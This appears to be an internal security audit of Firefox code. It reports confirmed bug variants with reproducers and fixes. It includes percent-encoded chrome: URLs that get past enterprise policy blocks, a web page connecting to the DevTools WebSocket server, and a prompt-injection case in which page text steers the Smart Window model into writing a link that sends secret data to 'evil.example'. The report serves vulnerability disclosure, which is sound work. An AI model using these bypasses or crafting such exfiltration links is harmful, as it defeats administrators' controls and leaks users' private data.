# frontend-extensions-devtools

File and line references are for /home/at/tmp/secvar2-src. Reproducers are in /tmp/secvar2/work/frontend-extensions-devtools/ (t1.py to t10.py), run against the test build of 2026-12-26 (prime without the 211 pending commits).

## 1. Storage access prompt: a long host is cut off, with the embedding site after it, and the hint is never shown

Rating: CONFIRMED (reproduced by layout measurement, t1.py). Severity: low (origin spoofing in a permission prompt).

- Original fix: bug 2044364 (49f87393586e): long unbroken names in popup notifications ran out of the panel. It sets `word-break: break-all` only for `.popup-notification-description-name` and `-second-name` (`toolkit/themes/shared/popupnotification.css:66`).
- Variant: `browser/modules/PermissionUI.sys.mjs`, `StorageAccessPermissionPrompt.get message` (about 2349): `host: this.prettifyHostPort(this.principal.hostPort), embeddingHost: ...` go straight into the message, so they land in a plain `<span>` of the description and don't get the rule.
- Path: a third-party iframe on a long host calls `document.requestStorageAccess()`. With `accounts.google.com.signin.secure.documents.drives.support.login.attacker.example` in `news.example`, the description is 464 px wide and its content 670 px; the text runs to x=957 while the panel ends at x=769 and clips. The registrable domain and the embedding site aren't visible, only the attacker-chosen left part is.
- Second bug in the same prompt: it sets `hintText` in `popupOptions` (2330-2336), but `#showNotification` then does `options.hintText = this.hintText;` (708), and the base getter returns undefined, so "You may want to block access if it's not clear why ..." never appears (measured: empty). Since cbefd73d45ac (bug 1900225).
- Upstream has both.
- Fix: `overflow-wrap: anywhere` on `.popup-notification-description` and `.popup-notification-hint-text`, and turn the hint into `get hintText()`.

## 2. The "open this link with an application" dialog runs off the window when the site's host is long

Rating: CONFIRMED (reproduced, t9.py, screenshot perm.png). Severity: low (origin spoofing in a permission dialog; same class as finding 1).

- Original fix: bug 2044364 (49f87393586e): long unbroken names in a prompt ran out of its panel.
- Variant: `toolkit/mozapps/handling/content/permissionDialog.js` `initL10n` (about 235-260) puts `host` (`userReadablePrincipal`, the pre-path) into `#description`, `#remember-label` and the wallet warning; `handler.css` has no wrapping rule for them. The tab dialog sizes itself to the content.
- Path: `news.example` embeds an iframe on a long host, which navigates to a `mailto:` or other external link. `shouldShowPrincipal` is true because the iframe's principal isn't the top one, so the dialog names the iframe's host. With a host of 185 characters starting with `accounts.google.com.signin.` in a window 1366 px wide, the dialog's box is 1579 px wide, starts at x=0, and the host is cut at the window's edge before its registrable domain. In narrower windows a shorter host does.
- Limits: the buttons are at the right end, so the button that accepts is partly or wholly outside the window as well (on Linux "Cancel" is the one still visible; on Windows the order is the other way round and more of the accept button stays visible; I didn't run it there). Whether the user can scroll the dialog wasn't checked. I opened the dialog through `nsContentDispatchChooser._prompt` with the iframe's principal, not through a real iframe.
- The other dialogs that show a host: `alert()`, `confirm()` and HTTP authentication titles (`adjustableTitle.js`) crop at the start and keep the end of the host, as they should (read, not run).
- Upstream: `origin/main` has the same `handler.css`, no fork diff known.
- Fix: `overflow-wrap: anywhere` on `#description`, `#remember-label` and the message bar's text (not tested; the dialog's preferred width may need a `max-width` too).

## 3. Links copied in a private window still go to the clipboard as ordinary data

Rating: CONFIRMED (every link read in the code, not run). Severity: low (private browsing URLs reach the Windows clipboard history and cloud clipboard, the macOS universal clipboard, and clipboard managers).

- Original fix: bug 1730261 (7fff04f1fe5b) marks as sensitive what the URL bar writes to the clipboard in a private window, in two places only.
- Mechanism: `widget/nsClipboardHelper.cpp` `CopyStringToClipboard` does `trans->Init(nullptr)` and calls `SetIsPrivateData(true)` only when the caller passes `Sensitive`; `nsBaseClipboard.cpp` doesn't derive it from the setting window context. The flag is read in `widget/windows/nsClipboard.cpp:531`, `cocoa/nsClipboard.mm:780`, `gtk/nsClipboard.cpp:336`, `android/nsClipboard.cpp:126`, and `nsTransferable.cpp:62` (large non-private data goes to a temporary file).
- Variants in the URL bar itself: "Copy clean link" in `browser/components/urlbar/content/UrlbarInputBase.mjs` `#createStripOnShareItem` (about 4967, `lazy.ClipboardHelper.copyString(strippedURI.displaySpec);`) and `SmartbarInput.mjs` `_initStripOnShare` (about 5431).
- Variants elsewhere: `browser/base/content/nsContextMenu.sys.mjs` copyEmail (2353), copyPhone (2373), copyLink (2382), copyStrippedLink (2406), copyMediaLocation (2665); `toolkit/modules/BrowserUtils.sys.mjs` `copyLinks` (329, `xferable.init(null)`), used for copying a tab's URL, the share menu, the sidebar and Firefox View; `PlacesUtils.sys.mjs` (about 1040); `DownloadsCommon.copyDownloadLink` (437); `allDownloadsView.js:636`; `textrecognition.mjs:155`; `selectTranslationsPanel.js:1223`; `GenAI.sys.mjs:824`; `Finder.sys.mjs` `SetClipboardSearchString` (892).
- A page's own copy (Ctrl+C) passes the load context and is right.
- Upstream has it too.
- Fix: in `nsClipboardHelper`, treat the data as private when the setting window context is in private browsing (most of these callers already pass one), and give `copyLinks` the window's load context.

## 4. Previewing a link in a private window writes the page's image address to the normal disk cache

Rating: CONFIRMED (reproduced, t5.py and t7.py). Severity: low (private browsing leaves a trace on disk; the user has to preview a link, and link previews are on by default).

- Original fix: bug 2081891 made the preview's page request use the tab's container and private state (`LinkPreviewChild.fetchHTML`), and bug 2082172 (d11a66924b17) did the same for contextual search. The preview's image was left out.
- Variant: `browser/components/genai/content/link-preview-card.mjs` `render` (482): `lazy.FaviconUtils.getMozRemoteImageURL(imageUrl, { colorScheme })`, where `imageUrl` is the page's `og:image`. Without a `principal` parameter, `image/remote/RemoteImageProtocolHandler.cpp` `AsyncReEncodeImage` (108) loads it with the system principal, whose origin attributes are the default ones.
- Path: preview a link in a private window. Measured: afterwards the default disk cache (privateBrowsingId 0) has an entry for the page's `og.png`, address and content; the page itself isn't there. By the same reading, a preview from a container tab loads its image in the default container (not run).
- Refutation tried: cookies aren't affected; the request sent none and stored none, although the server had a cookie in the normal jar and set one in its answer.
- Upstream has it too.
- Fix: pass `principal: Services.scriptSecurityManager.principalToJSON(createNullPrincipal(browser.browsingContext.originAttributes))`, as `dom/push/Declarative.cpp` does with its own principal. Tested: with it, the image loads and the normal disk cache has no entry. Better, make the parameter mandatory for addresses that come from a page.
- Not a security bug, but in the same line: the image never appears. `getMozRemoteImageURL` defaults to `stretch: true`, and without a size `GetImageSurface` fails with "Can't stretch without a desired image size" (since 3e7c069ee0d5, bug 2035971; measured: `naturalWidth` 0). Pass `stretch: false`.

## 5. The Smart Window chat doesn't disclose where a link goes when its label parses as any URL

Rating: CONFIRMED (reproduced, t3.py). Severity: low to moderate. The feature is off by default (`browser.smartwindow.enabled`), and the user has to click; but this disclosure is the only thing between a prompt injection that has made the model write private data into a URL and that URL being loaded.

- Original fix: bug 2085201 (6c4945865db4): text of a hostile page made the model put links the chat had never seen into a Smart Page. The same rule for chat messages is `#unfurlUnseenLinks` in `browser/components/aiwindow/ui/components/ai-chat-message/ai-chat-message.mjs` (about line 340): a link to an unseen URL is replaced by its label and the full, visible URL.
- Variant, same function: `const textUrl = URL.parse(textContent.trim()); if (textUrl) { // This is just a raw URL, no disclosure is needed. continue; }`. It never compares the label with `anchor.href`, and any "word: text" label parses as a URL.
- Path: the model, steered by page text it has read, writes `[https://bank.example/login](https://evil.example/?d=secret)` or `[Source: Mozilla](https://evil.example/?d=secret)`. Rendered result: a plain `<a href="https://evil.example/?d=secret">Source: Mozilla</a>`. With the label `your bank`, the URL is shown as intended. A click goes through `AIChatContent:OpenLink`, whose parent handler only checks the scheme.
- Refutation tried: nothing after `#unfurlUnseenLinks` puts the address back, and the parent doesn't know whether the URL was seen. The model doesn't need a URL token for this: raw URLs in its text are kept (the function's own comment says so).
- Upstream has it too (since cc9ee4bedfd2, bug 2023001).
- Fix: skip the disclosure only when `textUrl?.href === anchor.href`.

## 6. Pages blocked by enterprise policy open through a percent-encoded chrome: URL

Rating: CONFIRMED (reproduced, t2.py). Severity: low to moderate; only the local user going around an admin's policy, which is the same threat as the original fixes; web pages can't navigate to chrome:.

- Original fixes: bug 2085895 (98b755ba48f9), bug 2084028 (25da405ab30b), bug 2074651: policies that match URLs compared an unnormalized form.
- Variant: `toolkit/components/enterprisepolicies/PoliciesHelpers.sys.mjs`, `ChromeURLBlockPolicy.shouldLoad` (about line 1033): `let contentLocationSpec = contentLocation.spec.toLowerCase();` then `contentLocationSpec.startsWith(aboutPage.toLowerCase())`.
- Path: `blockAboutPage` stores `about:config` and the page's chrome URL. The chrome registry and the jar channel (`nsJARChannel.cpp:291`, `NS_UnescapeURL(mJarEntry)`) unescape the path, but the comparison doesn't. With about:config, about:support and about:addons blocked: the about: and plain chrome: URLs show "Blocked Page"; `chrome://global/content/%61boutconfig/aboutconfig.html`, `chrome://mozapps/content/extensions/%61boutaddons.html` and `chrome://global/content/%61boutSupport.xhtml` load, each with the system principal. The same function serves BlockAboutConfig, BlockAboutAddons, BlockAboutSupport, BlockAboutProfiles, DisableDeveloperTools (about:debugging, about:devtools-toolbox, about:profiling), PasswordManagerEnabled=false (about:logins).
- Refutation tried: `nsChromeRegistry::Canonify` works on the already unescaped path and only refuses unusual characters, so `%61` passes. The test build is unpackaged; for a packaged one I read the unescape in nsJARChannel but didn't run it. Not checked: whether prefs can really be changed in a page opened this way.
- Upstream has it too (no fork diff in the enterprisepolicies directories).
- Fix: compare a normalized form: percent-decode `contentLocation.filePath` (or compare `chromeRegistry.convertChromeURL()` of both), as `WebsiteFilter.normalizeURL` now does.

## 7. A web page can talk to the DevTools server when it listens for WebSockets

Rating: CONFIRMED (reproduced, t10.py). Severity: low (needs a flag or pref that is off by default).

- Original fix: bug 2084619 (ce6d1ba68b26) calls `Services.io.addBlockedLocalPort` for the ports of Marionette and the Remote Agent, so that pages can't connect to them.
- Variant: `devtools/shared/security/socket.js` `SocketListener.open` (`self._socket.asyncListen(self)`, 433) doesn't, and `devtools/server/socket/websocket-server.js` `processRequest` checks neither `Origin` nor `Host`, unlike `isOriginValid` and `isHostValid` in `remote/server/WebSocketHandshake.sys.mjs`.
- Path: a server started with `--start-debugger-server ws:PORT` (or with `devtools.debugger.remote-websocket`, or the Browser Toolbox with `devtools.debugger.chrome-debugging-websocket`). `new WebSocket("ws://127.0.0.1:PORT/")` in an ordinary page connected, got the root actor's greeting and an answer to `getRoot` with the preference, addons and process actors. That is full control of the browser.
- What stands in the way: the connection prompt, `devtools.debugger.prompt-connection`, which is false in builds without `MOZILLA_OFFICIAL` (`all.js` about 3963; the test build had it false, so there was no prompt); and Local Network Access, which asks the user before a page from the Internet may connect to localhost (my page was on localhost, which isn't asked). The plain TCP protocol, which is the default, can't be spoken from a page.
- Upstream has the same code; its prompt is on in every official build since bug 2081087.
- Fix: check `Origin` and `Host` in `processRequest` as the Remote Agent does (Firefox's own WebSocket client connects from a privileged window; check which `Origin` it sends before refusing all), and call `addBlockedLocalPort` in `open` and `removeBlockedLocalPort` in `close`.

## 8. Popup notifications don't show their origin line any more

Rating: CONFIRMED (reproduced by layout measurement, t1.py). Severity: low.

- Class: origin display (2044364, 2067647).
- `toolkit/content/widgets/popupnotification.js:85`: `<a class="popup-notification-origin header" crop="center"></a>`. The markup is XUL, so this is an unknown XUL element whose `value` attribute isn't rendered; its height is 0. It was a `<label>` until 4b956a9e8dbe (bug 2029258, 2026-05-06). Upstream has it too.
- Effect: prompts that pass `displayURI` and don't name the site in the message don't tell the user which site is asking: `browser/base/content/browser-addons.js` `showInstallConfirmation` (1062, "addon-install-confirmation") and the handler at 1285 ("addon-install-disabled", which offers to turn installs on, and "addon-install-webapi-blocked", "-policy-blocked", "-origin-blocked"). Permission prompts pass `displayURI: false` and "addon-install-blocked" has the name in its message, so those are fine.
- Fix: make it a `<label>` again.

## Weak leads

- `browser/base/content/browser-siteIdentity.js` `_isEV` (98), `_qwac` (1052, 1223): the 2085837 fix isn't in the older identity panel; reachable only with `browser.urlbar.trustPanel.featureGate` false (default true).
- `IdentityCredentialPromptService.sys.mjs` `showAccountListPrompt`: `provider: providerName || displayDomain` lets the identity provider's own name hide its domain; the feature is off by default.
- `PermissionUI.getPrincipalName`, `webrtcUI.getHostOrExtensionName`: an extension named like a host looks like that host.
- Extension names passed unescaped as l10n arguments (Fluent's DOM overlays allow a little markup): `permissionDialog.js:242`, `browser-unified-extensions.js:200`, `home-startup.mjs:96`, `addon-list.mjs:185`, `browser-addons.js:1783`; visual only.
- `Policies.sys.mjs` Cookies.Block doesn't clear stored cookies of the trailing-dot form of the host; negligible.
- `toolkit/components/alerts/alert.js:56`: the source label of XUL alerts has no crop; only on systems without native notifications.
- `toolkit/actors/AboutHttpsOnlyErrorParent.sys.mjs` `tryPingSecureWWWLink`: `fetch("https://www." + ...)` in the parent without the tab's origin attributes, so a private window's host is contacted in the normal context; the pref `dom.security.https_only_mode_error_page_user_suggestions` is false by default.
- `link-preview-card.mjs` `handleLink` (105) and `browser/components/genai/chat.js` `openLink` (119): open with `createNullPrincipal({})` and no `userContextId`, so a new tab from a container tab is in the default container.
- `browser/actors/ContentSearchParent.sys.mjs` (about 287): passes `inPrivateBrowsing` for suggestions, but no `userContextId`.
- `devtools/shared/network-observer/NetworkLocalMode.sys.mjs` `interceptChannelWithPath`: `decodeURI(channel.URI.filePath)` is outside the `try`, so a malformed escape such as `/%ff` throws and the request goes to the real server instead of getting a 404 (what 2064034 was about, for other input).
- `browser/base/jar.mn:5` `content browser ... contentaccessible=yes` (also nimbus, branding, usercontext and two DevTools style packages): web pages can still load everything under `chrome://browser/content/`, which tells them version and channel; static files only. What is left after 2088635.

## Bugs in the group

| Bug | What it was | Result |
|---|---|---|
| 1598175 | URL bar's overflow fade hid the base domain | complete, no variants found (the other cropped titles keep the end) |
| 1730261 | URL bar copies in private windows not marked sensitive | variant: see 3 |
| 2044364 | long second name ran out of popup notifications | variants: see 1, 2, 8 |
| 2058614 | Lit's template parsing, patched for privileged pages | complete, no variants found; later vendoring kept the patches |
| 2063652 | HTML injection in Local Mode's directory listing (test; fix 71b78e3206b8) | complete, no variants found |
| 2064034 | invalid URLs in Local Mode (test; fix 952eb3bc0417) | complete for `%00` and `..`; weak lead for malformed escapes |
| 2067647 | pointer lock warning showed the wrong origin | complete, no variants found |
| 2071101 | Cookies.Block kept cookies that were already there | complete, no variants found; weak lead |
| 2074620 | newtab horoscope widget | not security |
| 2074806 | session id shared between protocol client and internals | complete, no variants found |
| 2075126 | selector built from a string in the identity panel | complete, no variants found |
| 2075147 | DisablePasswordReveal not applied in the context menu and the passwords sidebar | complete, no variants found |
| 2077418 | unescaped selector in the web console | complete, no variants found |
| 2078167 | unescaped text in `text/html` for bookmarks and links | complete, no variants found |
| 2079176 | all capabilities sent to content processes | complete, no variants found (read only the diff) |
| 2079182, 2081176 | slow script dialog's Debug button started DevTools; now removed | complete, no variants found (read only the diff) |
| 2082172 | contextual search ignored container and private state | variant: see 4; weak leads |
| 2083088 | callback freed during TextGeneration | complete, no variants found |
| 2083343 | RemoteSettings compared record ids loosely | complete, no variants found |
| 2083874 | newtab horoscope widget | not security |
| 2084028 | AllowedDomainsForApps missed a trailing dot | complete; class: see 6 |
| 2084619 | web pages could reach Marionette and Remote Agent ports | variant: see 7 |
| 2084759 | DOMParser in the Lit patches | complete, no variants found |
| 2085124 | about:studies actor allowed for more than its page | complete, no variants found in `DesktopActorRegistry` and `ActorManagerParent` beyond the known ones |
| 2085201 | hostile page text steered links in Smart Pages | variant: see 5 |
| 2085424 | old DevTools screenshot path | complete, no variants found (read only the diff) |
| 2085544 | cc-csc filled in frames of another origin than the trigger | complete for fill, preview, clear and capture; the rules match Chrome's as I remember them, not compared with its published text |
| 2085837 | QWAC and EV shown on insecure connections | complete for the trust panel; weak lead for the old one |
| 2085895 | WebsiteFilter matched paths that weren't normalized | variant: see 6 |
| 2088635 | toolkit/content files loadable by web pages | complete; weak lead on what remains |

## Not examined

- Host names on the error pages (`aboutNetError.mjs`, `net-error-card.mjs`), the tab hover preview and the screen sharing picker with long or right-to-left hosts.
- Bug 1847625 and the policies of bug 2074651 beyond reader mode, view-source: and chrome: addresses; both are in the platform group.
